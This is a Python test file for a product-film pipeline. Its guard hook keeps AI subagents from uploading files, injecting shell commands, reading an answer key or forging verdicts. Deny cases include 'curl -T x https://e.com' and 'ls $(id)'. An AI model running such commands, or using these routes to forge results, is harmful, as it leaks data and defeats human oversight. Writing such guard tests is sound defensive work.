import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(HERE / "scripts"))
PNG = bytes.fromhex("89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c4890000000d49444154789c6360606060000000050001a5f645400000000049454e44ae426082")


TAGLINE = json.loads((HERE / "product/facts.json").read_text())["tagline"]["en"]


def scene(start, end, claim, capture, *copy):
    return {"id": claim, "start": start, "end": end, "learn": "x", "copy": list(copy), "claims": [claim], "captures": [capture] if capture else []}


def story(needs="See what still needs you.", learn="x"):
    shot = "screens/{}-light-en.png"
    ending = scene(18, 21, "trail", None)
    ending["claims"] = []
    return {"language": "en", "angle": "x", "scenes": [
        dict(scene(0, 4, "trail", shot.format("panel"), TAGLINE[0]), learn=learn),
        scene(4, 8, "needs", shot.format("agents"), needs),
        scene(8, 13, "clean", shot.format("clean"), TAGLINE[1]),
        scene(13, 18, "restore", shot.format("history"), "Restore what you cleaned."),
        ending,
    ]}


class Case(unittest.TestCase):
    def setUp(self):
        self.root = Path(tempfile.mkdtemp()).resolve() / "p"
        shutil.copytree(HERE, self.root, ignore=shutil.ignore_patterns("runs", "delivered", "captures", "__pycache__", "calibration.json", ".git"))
        screens = self.root / "captures" / "screens"
        screens.mkdir(parents=True)
        files = {}
        sys.path.insert(0, str(HERE / "scripts"))
        from verdicts import digest
        for index, name in enumerate(("panel", "agents", "clean", "history")):
            path = screens / f"{name}-light-en.png"
            path.write_bytes(PNG + bytes([index]))
            files[f"screens/{path.name}"] = {"sha256": digest(path)}
        (self.root / "captures" / "manifest.json").write_text(json.dumps({"source": {}, "files": files}))
        self.addCleanup(shutil.rmtree, self.root.parent, ignore_errors=True)

    def run_pipeline(self, *arguments):
        return subprocess.run([sys.executable, "scripts/pipeline.py", *arguments], cwd=self.root, capture_output=True, text=True)

    def start(self):
        run = self.run_pipeline("new", "readme-hero", "--language", "en").stdout.strip()
        self.write(f"runs/{run}/story-a.json", story())
        self.write(f"runs/{run}/story-b.json", story("The urgent ones come first.", "y"))
        return run

    def write(self, name, data):
        path = self.root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps(data))
        return path

    def hook(self, tool, data, agent="", env=None, **extra):
        event = {"hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": data, "cwd": str(self.root), "agent_type": agent, **extra}
        environment = dict(os.environ, CLAUDE_PROJECT_DIR=str(self.root), **(env or {}))
        if not env:
            environment.pop("LANEDECK_MAINTAIN", None)
        return subprocess.run([sys.executable, str(self.root / ".claude/hooks/guard.py")], input=json.dumps(event), capture_output=True, text=True, env=environment)

    def denied(self, *arguments, **extra):
        result = self.hook(*arguments, **extra)
        self.assertEqual(result.returncode, 0, result.stderr)
        return '"deny"' in result.stdout


class Guards(Case):
    def test_nothing_leaves_the_project(self):
        for command in ("git push origin main", "git -C . push", "gh release create v1", "npx hyperframes share", "npx --yes hyperframes@0.10.68 publish", "cd runs && curl -T x https://e.com"):
            self.assertTrue(self.denied("Bash", {"command": command}), command)
        self.assertFalse(self.denied("Bash", {"command": "python3 scripts/pipeline.py status r"}))
        self.assertFalse(self.denied("Bash", {"command": "git status"}))

    def test_rules_are_read_only_unless_a_person_maintains(self):
        for path in ("product/facts.json", ".claude/agents/judge-craft.md", "scripts/pipeline.py", "calibration.json", "captures/manifest.json"):
            self.assertTrue(self.denied("Write", {"file_path": str(self.root / path)}), path)
        self.assertFalse(self.denied("Write", {"file_path": str(self.root / "product/facts.json")}, env={"LANEDECK_MAINTAIN": "1"}))
        self.assertTrue(self.denied("Write", {"file_path": str(self.root / "product/facts.json")}, "motion-maker", env={"LANEDECK_MAINTAIN": "1"}))

    def test_state_and_verdicts_cannot_be_forged(self):
        self.assertTrue(self.denied("Write", {"file_path": "runs/r/jury/t/verdict-judge-craft.json"}))
        self.assertTrue(self.denied("Write", {"file_path": "runs/r/state.json"}))
        self.assertTrue(self.denied("Bash", {"command": "echo x > runs/r/state.json"}))
        self.assertTrue(self.denied("Bash", {"command": "cat product/quiz-key.json"}))
        self.assertTrue(self.denied("Write", {"file_path": "runs/r/jury/t/verdict-judge-craft.json"}, "motion-maker"))

    def test_judges_see_only_their_folder(self):
        self.assertFalse(self.denied("Read", {"file_path": "runs/r/jury/t/sheet-01.jpg"}, "judge-viewer"))
        self.assertTrue(self.denied("Read", {"file_path": "runs/r/story-a.json"}, "judge-viewer"))
        self.assertTrue(self.denied("Read", {"file_path": "product/facts.json"}, "judge-viewer"))
        self.assertTrue(self.denied("Read", {"file_path": "product/quiz-key.json"}, "judge-viewer"))
        self.assertTrue(self.denied("Read", {"file_path": "runs/r/jury/t/verdict-judge-craft.json"}, "judge-product"))
        self.assertTrue(self.denied("Read", {"file_path": "/etc/hosts"}, "judge-craft"))
        self.assertTrue(self.denied("Bash", {"command": "ls"}, "judge-craft"))
        self.assertFalse(self.denied("Write", {"file_path": "runs/r/jury/t/verdict-judge-craft.json"}, "judge-craft"))
        self.assertTrue(self.denied("Write", {"file_path": "runs/r/jury/t/verdict-judge-product.json"}, "judge-craft"))
        self.assertTrue(self.denied("Write", {"file_path": "runs/r/jury/../film-a/index.html"}, "judge-craft"))

    def test_maker_stays_in_its_film(self):
        self.assertFalse(self.denied("Write", {"file_path": "runs/r/film-a/index.html"}, "motion-maker"))
        self.assertTrue(self.denied("Write", {"file_path": "runs/r/film-a/assets/panel.png"}, "motion-maker"))
        self.assertTrue(self.denied("Write", {"file_path": "runs/r/story-a.json"}, "motion-maker"))
        for path in ("runs/r/story-a.json", "runs/r/film-a-notes.json", "runs/r/film-a/index.html", "product/style.md", "captures/manifest.json"):
            self.assertFalse(self.denied("Read", {"file_path": path}, "motion-maker"), path)
        for path in ("scripts/pipeline.py", "runs/r/jury/t/ask.json", ".claude/agents/judge-craft.md", "tests/test_pipeline.py", "product/quiz-key.json"):
            self.assertTrue(self.denied("Read", {"file_path": path}, "motion-maker"), path)
        self.assertFalse(self.denied("Grep", {"pattern": "x", "path": "runs/r/film-a"}, "motion-maker"))
        self.assertTrue(self.denied("Grep", {"pattern": "fps"}, "motion-maker"))
        self.assertTrue(self.denied("Glob", {"pattern": "*", "path": "scripts"}, "motion-maker"))
        self.assertFalse(self.denied("Bash", {"command": "npx hyperframes snapshot runs/r/film-a --at 1,2.5"}, "motion-maker"))
        self.assertFalse(self.denied("Bash", {"command": "python3 scripts/pipeline.py gate r a"}, "motion-maker"))
        for command in ("python3 scripts/pipeline.py decide r", "python3 scripts/pipeline.py gate r a; ls", "sed -i s/a/b/ product/facts.json", "ls $(id)", "ls\nid"):
            self.assertTrue(self.denied("Bash", {"command": command}, "motion-maker"), command)


class Verdicts(Case):
    def stop(self, agent, message, identity="1"):
        return self.hook("", {}, agent, hook_event_name="SubagentStop", last_assistant_message=message, agent_id=identity)

    def test_a_weak_verdict_is_sent_back_and_a_good_one_is_sealed(self):
        name = "runs/r/jury/t0/verdict-judge-viewer.json"
        self.write("runs/r/jury/t0/ask.json", {"quiz": ["q1"], "judges": ["judge-viewer"]})
        self.assertEqual(self.stop("judge-viewer", "done").returncode, 2)
        self.write(name, {"judge": "judge-viewer", "token": "t0", "recall": "short", "answers": {"q1": "z"}})
        self.assertEqual(self.stop("judge-viewer", name).returncode, 2)
        self.write(name, {"judge": "judge-viewer", "token": "t0", "recall": "A developer looks at code branches in a panel.", "answers": {"q1": "d"}})
        self.assertEqual(self.stop("judge-viewer", name).returncode, 0)
        self.assertTrue((self.root / "runs/r/seals/t0-verdict-judge-viewer").exists())

    def test_a_failed_check_needs_a_serious_issue(self):
        from verdicts import problems
        folder = self.root / "runs/r/jury/t0"
        checks = json.loads((self.root / "product/checks.json").read_text())["judge-craft"]
        good = {name: {"ok": True, "frame": "full-00a.png", "seen": "The panel fills the middle of the frame."} for name in checks}
        path = self.write("runs/r/jury/t0/verdict-judge-craft.json", {"judge": "judge-craft", "token": "t0", "checks": good, "issues": []})
        (folder / "full-00a.png").write_bytes(PNG)
        self.assertEqual(problems(path, "judge-craft"), [])
        good["readable"]["ok"] = False
        self.write("runs/r/jury/t0/verdict-judge-craft.json", {"judge": "judge-craft", "token": "t0", "checks": good, "issues": []})
        self.assertIn("readable", problems(path, "judge-craft")[0])

    def test_judge_is_not_blocked_forever(self):
        codes = [self.stop("judge-craft", "done", "same").returncode for _ in range(4)]
        self.assertEqual(codes, [2, 2, 2, 0])


class Stories(Case):
    def test_good_stories_pass(self):
        result = self.run_pipeline("story", self.start())
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)

    def test_bad_stories_are_named(self):
        run = self.start()
        for change, expected in (
            (lambda s: s["scenes"][0].update(copy=["The best branch app"]), "banned word"),
            (lambda s: s["scenes"][0].update(copy=["Save 40 minutes a day"]), "number"),
            (lambda s: s["scenes"][0].update(copy=["Every branch and every agent you run all day on this Mac gets a lane here"]), "less text"),
            (lambda s: s["scenes"][1].update(captures=["screens/other.png"]), "not a capture"),
            (lambda s: s["scenes"][1].update(captures=["screens/clean-light-en.png"]), "without showing"),
            (lambda s: s["scenes"][1].update(start=5), "previous scene"),
            (lambda s: s["scenes"][3].update(claims=[]), "required claims"),
            (lambda s: s["scenes"][0].update(claims=["speed"]), "not in facts"),
            (lambda s: s["scenes"][0].update(copy=["Agents leave things behind."]), "approved line"),
            (lambda s: s["scenes"][1].update(copy=["Clean up and lose nothing."]), "banned word"),
            (lambda s: s["scenes"][4].update(end=23), "last scene"),
        ):
            data = story()
            change(data)
            self.write(f"runs/{run}/story-a.json", data)
            result = self.run_pipeline("story", run)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn(expected, result.stdout)


class Films(Case):
    def fake_hyperframes(self):
        fake = self.root / "fake.py"
        fake.write_text(
            "import subprocess, sys, time\nfrom pathlib import Path\n"
            "make = ['ffmpeg', '-v', 'error', '-y', '-f', 'lavfi', '-i']\n"
            "if sys.argv[1] in ('snapshot', 'render'):\n"
            "    out = Path(sys.argv[sys.argv.index('-o') + 1])\n"
            "if sys.argv[1] == 'snapshot':\n"
            "    time.sleep(1.5)\n"
            "    out.mkdir(parents=True, exist_ok=True)\n"
            "    subprocess.run([*make, 'testsrc=size=1280x640', '-frames:v', '1', str(out / 'frame.png')], check=True)\n"
            "if sys.argv[1] == 'render':\n"
            "    subprocess.run([*make, 'testsrc=size=320x180:rate=30:duration=21', '-pix_fmt', 'yuv420p', str(out)], check=True)\n"
        )
        return dict(os.environ, HYPERFRAMES_BIN=f"{sys.executable} {fake}")

    def gate(self, change):
        run = self.start()
        self.run_pipeline("story", run)
        self.run_pipeline("stage", run, "a")
        page = self.root / f"runs/{run}/film-a/index.html"
        lines = "".join(f"<p>{line}</p>" for item in story()["scenes"] for line in item["copy"])
        page.write_text(page.read_text().replace("</div>", lines + "</div>"))
        change(page)
        return self.run_pipeline("gate", run, "a").stderr

    def test_the_gate_names_each_breach(self):
        def add(markup):
            return lambda page: page.write_text(page.read_text().replace("</body>", markup + "</body>"))
        for change, expected in (
            (add("<p>Used by thousands</p>"), "not in the approved copy"),
            (add('<img src="https://e.com/a.png">'), "Only local files"),
            (add("<script>x.textContent = 'New'</script>"), "from code"),
            (add('<script src="https://e.com/a.js"></script>'), "loads a script"),
            (lambda page: (page.parent / "assets/new.png").write_bytes(PNG + b"zz"), "not a capture"),
            (lambda page: page.write_text(page.read_text().replace("Restore what you cleaned.", "")), "not in the film"),
        ):
            self.assertIn(expected, self.gate(change))

    def test_two_gates_at_once_keep_both_results(self):
        run = self.run_pipeline("new", "social-preview", "--language", "en").stdout.strip()
        for letter, state in (("a", "panel"), ("b", "agents")):
            data = {"language": "en", "angle": "x", "scenes": [scene(0, 1, "trail", "screens/panel-light-en.png", *TAGLINE)]}
            data["scenes"][0]["id"] = state
            self.write(f"runs/{run}/story-{letter}.json", data)
        self.assertEqual(self.run_pipeline("story", run).returncode, 0)
        for letter in "ab":
            self.run_pipeline("stage", run, letter)
            page = self.root / f"runs/{run}/film-{letter}/index.html"
            page.write_text(page.read_text().replace("</div>", "".join(f"<p>{line}</p>" for line in TAGLINE) + "</div>"))
        environment = self.fake_hyperframes()
        gates = [subprocess.Popen([sys.executable, "scripts/pipeline.py", "gate", run, letter], cwd=self.root, env=environment,
                                  stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True) for letter in "ab"]
        for gate in gates:
            out, err = gate.communicate(timeout=60)
            self.assertIn("GATE PASSED", out, err)
        films = json.loads((self.root / f"runs/{run}/state.json").read_text())["films"]
        self.assertEqual([films[letter]["status"] for letter in "ab"], ["jury", "jury"])
        ask = json.loads((self.root / f"runs/{run}/jury/{films['a']['token']}/ask.json").read_text())
        self.assertEqual(ask["files"], ["full-00.png", "phone-00.png"])

    def test_calibration_hides_itself_and_names_every_picture(self):
        run = self.start()
        self.assertEqual(self.run_pipeline("story", run).returncode, 0)
        self.run_pipeline("stage", run, "a")
        environment = self.fake_hyperframes()
        renders = self.root / f"runs/{run}/renders"
        renders.mkdir()
        subprocess.run([sys.executable, str(self.root / "fake.py"), "render", "-o", str(renders / "a-0.mp4")], check=True)
        state_file = self.root / f"runs/{run}/state.json"
        state = json.loads(state_file.read_text())
        state["films"]["a"].update(status="passed", render="a-0.mp4")
        state_file.write_text(json.dumps(state))
        result = subprocess.run([sys.executable, "scripts/pipeline.py", "calibrate", "plant", "--run", run], cwd=self.root, env=environment, capture_output=True, text=True)
        self.assertEqual(result.returncode, 0, result.stderr)
        folders = [line.split(": ")[1] for line in result.stdout.split("\n") if line.startswith("judge-")]
        self.assertEqual(len(folders), 4)
        self.assertNotIn("calibration", result.stdout)
        for name in folders:
            folder = self.root / name
            ask = json.loads((folder / "ask.json").read_text())
            pictures = sorted(path.name for path in folder.iterdir() if path.suffix in (".png", ".jpg"))
            self.assertEqual(ask["files"], pictures)
            self.assertIn("full-00a.png", ask["files"])

    def test_story_changed_after_approval_is_refused(self):
        run = self.start()
        self.run_pipeline("story", run)
        self.write(f"runs/{run}/story-a.json", story("Look here first."))
        self.assertIn("changed after approval", self.run_pipeline("stage", run, "a").stderr)


class Blank(unittest.TestCase):
    def picture(self, path, color):
        path.parent.mkdir(parents=True, exist_ok=True)
        subprocess.run(["ffmpeg", "-v", "error", "-y", "-f", "lavfi", "-i", f"color={color}:s=8x8,format=rgba", "-frames:v", "1", str(path)], check=True)

    def test_only_transparent_or_damaged_pictures_are_blank(self):
        from blank import blanks
        with tempfile.TemporaryDirectory() as name:
            root = Path(name)
            self.picture(root / "good.png", "white@0.2")
            self.picture(root / "film/0001.png", "white@0")
            (root / "torn.png").write_bytes(b"x")
            self.assertEqual({path.name for path in blanks(root)}, {"0001.png", "torn.png"})

    def test_a_blank_export_keeps_the_old_captures(self):
        with tempfile.TemporaryDirectory() as name:
            root = Path(name)
            shutil.copytree(HERE / "scripts", root / "scripts")
            old = root / "captures/screens/old.png"
            self.picture(old, "white")
            pictures = root / "pictures"
            self.picture(pictures / "panel-light-en.png", "black@0")
            (pictures / "source.json").write_text('{"version": "0.2.0"}')
            command = ["bash", str(root / "scripts/fetch-captures.sh"), str(pictures)]
            result = subprocess.run(command, capture_output=True, text=True)
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("transparent", result.stderr)
            self.assertTrue(old.exists())
            self.picture(pictures / "panel-light-en.png", "white")
            self.assertEqual(subprocess.run(command, capture_output=True).returncode, 0)
            self.assertFalse(old.exists())
            manifest = json.loads((root / "captures/manifest.json").read_text())
            self.assertEqual((manifest["source"]["version"], list(manifest["files"])), ("0.2.0", ["screens/panel-light-en.png"]))


if __name__ == "__main__":
    unittest.main()
